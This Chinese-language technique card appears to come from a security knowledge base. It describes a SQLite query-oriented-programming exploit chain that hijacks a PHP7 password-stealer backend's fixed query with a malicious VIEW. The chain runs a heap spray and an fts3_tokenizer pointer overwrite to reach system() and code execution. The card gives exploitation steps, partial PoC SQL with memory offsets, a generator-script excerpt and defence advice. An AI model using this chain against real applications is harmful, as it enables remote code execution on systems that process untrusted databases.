---
id: web-generic-sqli-sqlite-qop-full-chain-php-password-stealer-c2
title: SQLite QoP 完整链：PHP7 密码窃取器后端 SELECT BodyRich FROM Notes 被 VIEW Notes 劫持 → heap_spray / override_simple_tokenizer / trigger_malicious_tokenizer 三段链 → RCE（QOP.py 生成）
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-qop-full-chain-php-password-stealer-c2-rce
tags:
- sqlite
- sqli
- qop
- php
- rce
- password-stealer
- c2
- exploit-chain
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T04:03:10+08:00'
  notes: 已对照 content.md 与截图核对：PHP processnote 的 new SQLite3 与 SELECT BodyRich FROM Notes(图02/32)、VIEW Notes 三段链(图33)、heap_spray 链(图34)、QOP.py 生成片段(图37)均一致；修正一处版本表述：原文演示 shell 为 SQLite 3.24.0，PHP7 用的是早于 3.20 的版本(此前写成『SQLite 3.24.0 早于 3.20』自相矛盾)；未本机复现。
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-qop-full-chain-php-password-stealer-c2/
draft: false
kb_aliases:
- SQLite QoP 完整链
- 密码窃取器 C2 SQLite RCE
- VIEW Notes 劫持
- heap_spray view
- override_simple_tokenizer
- trigger_malicious_tokenizer
- QOP.py
- notezilla SQLite
---

## 一句话结论

把前面的查询劫持 + QoP 原语接到真实目标上：密码窃取器 C2 后端（PHP7）收到攻击者提交的 SQLite 数据后，`new SQLite3($FileDB)` 并执行固定查询 `SELECT BodyRich FROM Notes`。攻击者在数据的 sqlite_master 里用 `CREATE VIEW Notes AS SELECT ((SELECT * FROM heap_spray)+(SELECT * FROM override_simple_tokenizer)+(SELECT * FROM trigger_malicious_tokenizer)) AS BodyRich` 劫持这条查询，一查就顺序执行三段 QoP 链：堆喷假 tokenizer → 覆写 simple tokenizer → 实例化 FTS3 触发 xCreate → `system` 命令执行。

## 原理

- **目标代码（PHP7）**：

  ```php
  private function processnote($Data)
  {
      $FileDB = GetTempFile('notezilla');
      if(!file_put_contents($FileDB, $Data)) return FALSE;
      $db = new SQLite3($FileDB);
      if(!$db) return FALSE;
      $Datax = $db->query('SELECT BodyRich FROM Notes');
      $Result = '';
      while($Element = $Datax->fetchArray()) {
          $Data__ = rtf2text($Element['BodyRich']);
          ...
      }
      $this->insert_downloads(substr($Result, 0, 20) . ".txt", $Result);
      $db->close(); ...
  }
  ```

  `$Data` 是攻击者提交的内容（密码窃取器收集的“SQLite 文件”）；后端把它写临时文件后直接用 SQLite3 打开并执行 `SELECT BodyRich FROM Notes`——DB 内容/DDL 完全由攻击者控制。
- **查询劫持**：在 sqlite_master 把 `Notes` 定义成 VIEW（`CREATE VIEW Notes AS SELECT ((SELECT * FROM heap_spray) + (SELECT * FROM override_simple_tokenizer) + (SELECT * FROM trigger_malicious_tokenizer)) AS BodyRich;`）。执行原查询时的表达式求值会连带执行三个子查询 = 三条 QoP 链。
- **三段链**（用 SQL VIEW 链式实现）：
  1. `heap_spray`：`CREATE VIEW heap_spray AS SELECT replace(hex(zeroblob(10000)), "00", x'4141414141414141' || p64_simple_create.col || p64_simple_destroy.col || p64_system.col) FROM p64_simple_create JOIN p64_simple_destroy JOIN p64_system;` —— 把假 tokenizer（含 xCreate=simpleCreate、xDestroy=simpleDestroy 以及最终的 system 指针）铺满堆；
  2. `override_simple_tokenizer`：用 `fts3_tokenizer('simple', <假对象地址>)` 覆盖全局 simple tokenizer 指针；
  3. `trigger_malicious_tokenizer`：`CREATE VIRTUAL TABLE ... USING fts3(...)` 实例化触发被覆盖的 tokenizer 函数指针 → `system(...)`。
- **p64_simple_create 等链**：由泄漏→解包→算术→打包 的原语组成（见 QoP 卡）：`u64_leak → u64_libsqlite_base = u64_leak - 3164384 → u64_simple_create = base + 959524 → p64_simple_create`；`p64_system` 同理。
- **QOP.py**：原文把这一堆重复的查询用 pwntools 风格脚本生成（`qop_chain.append('CREATE VIEW le_leak AS SELECT hex(fts3_tokenizer("simple")) AS col;')`、`flip_end(...)`、`u64(...)`、`math_with_const(...)`、`p64(...)`、`fake_obj(...)`、`heap_spray(...)` 等）。
- 全部内存泄漏基于 `fts3_tokenizer('simple')` 指针接口（原文演示的 sqlite3 shell 为 SQLite 3.24.0；原文称 PHP7 用较早版本编译、未含 3.20 的 bindptr 缓解，新版可用 CVE-2019-8457 替代）。

## 触发条件

- 目标（如窃密木马 C2）会打开攻击者可控的 SQLite 文件并执行固定查询（`SELECT ... FROM <表>`）。
- PHP7 + 受影响/可用的 SQLite（可调 `fts3_tokenizer` 指针接口，能建 FTS3 虚拟表）。
- 知道该 libsqlite 的偏移（base/simpleCreate/simpleDestroy/system 偏移，按版本适配）。
- 后端进程权限足够执行命令。

## 利用步骤

1. 审计目标代码找固定查询的表/列名（如 `SELECT BodyRich FROM Notes`）。
2. 用 QOP.py 生成说明语句：leak → flip_end → u64 → 指针算术 → p64 → fake_obj → heap_spray。
3. 把目标表（Notes）替换为 VIEW，将 heap_spray / override_simple_tokenizer / trigger_malicious_tokenizer 三个 VIEW 串起来。
4. 把这些 VIEW + 链表 + hex_map 写入 SQLite 数据库文件（即提交给后端的 SQLite 数据）。
5. 后端 `new SQLite3($FileDB)` → `SELECT BodyRich FROM Notes` → 触发三段链 → `system(...)` → RCE。

## PoC

```sql
-- 劫持目标查询（Notes 原表替换为 VIEW）
CREATE VIEW Notes AS SELECT (
  (SELECT * FROM heap_spray) +
  (SELECT * FROM override_simple_tokenizer) +
  (SELECT * FROM trigger_malicious_tokenizer)
) AS BodyRich;

-- 链路1：堆喷假 tokenizer（xCreate/xDestroy 来自泄漏计算，p64_system 指 system）
CREATE VIEW heap_spray AS SELECT replace(hex(zeroblob(10000)), "00",
  x'4141414141414141' || p64_simple_create.col || p64_simple_destroy.col || p64_system.col)
FROM p64_simple_create JOIN p64_simple_destroy JOIN p64_system;

-- 链路2：覆盖 simple tokenizer 指针（指向堆喷的假对象地址）
-- SELECT fts3_tokenizer('simple', <fake object address>);
-- 链路3：实例化 FTS3 表触发 xCreate
-- CREATE VIRTUAL TABLE ... USING fts3(...);

-- p64_simple_create 等由以下链式 VIEW 组成（QoP 原语）
CREATE VIEW u64_libsqlite_base AS SELECT ((SELECT col FROM u64_leak) - (SELECT '3164384')) as col;
CREATE VIEW u64_simple_create AS SELECT ((SELECT col FROM u64_libsqlite_base) + (SELECT '959524')) as col;
CREATE VIEW p64_simple_create AS SELECT cast(
  (SELECT val FROM hex_map WHERE int = (((SELECT col FROM u64_simple_create) / (1 << 0)) % 256)) ||
  ... (1 << 56) ...
) as blob) as col;
```

```python
# QOP.py 生成（pwntools 风格）
print("[+] Generating binary leak statements")
qop_chain.append('CREATE VIEW le_leak AS SELECT hex(fts3_tokenizer("simple")) AS col;')
qop_chain.append(flip_end('bin_leak', 'le_bin_leak'))
qop_chain.append(u64('u64_bin_leak', 'bin_leak'))
print("[+] Generating offsets calculation statements")
qop_chain.append(math_with_const('u64_libsqlite_base', 'u64_bin_leak', '-', SIMPLE_MODULE_OFFSET))
qop_chain.append(math_with_const('u64_simple_create', 'u64_libsqlite_base', '+', SIMPLE_CREATE_OFFSET))
qop_chain.append(p64('p64_simple_create', 'u64_simple_create'))
...
qop_chain.append(heap_spray('heap_spray', 10000, 'fake_tokenizer'))
```

原文在 PHP7 密码窃取器后端完成 RCE 并附 Demo；未在本机复现。

## 变体与关联

- 原语：[[web-generic-sqli-sqlite-qop-query-oriented-programming-primitives]]、[[web-generic-sqli-sqlite-cve-2015-7036-fts3-tokenizer-pointer-leak-overwrite]]、[[web-generic-sqli-sqlite-malicious-db-ddl-patch-view-query-hijack]]。
- iOS 同类落地：[[mobile-ios-addressbook-sqlitedb-replace-persistence-fts3-tokenizer]]。
- 变体：任何“打开攻击者可控 SQLite 并固定查询”的组件（备份恢复、导入功能、客户端本地库）都是候选。

## 检测与防御

- 不要将外部来的 SQLite 文件直接 `new SQLite3()` 查询：校验 schema（拒绝 VIEW/触发器/虚拟表）、只读打开、限制可用函数、用白名单表。
- 升级 SQLite 并禁用 fts3_tokenizer 指针接口 / 不编译 FTS3。
- 监控 SQL 日志中 `fts3_tokenizer`、`zeroblob`、`replace(hex(` 等 QoP 特征；对后端进程做行为监控。
- 最小权限运行后端，禁止其执行 shell。
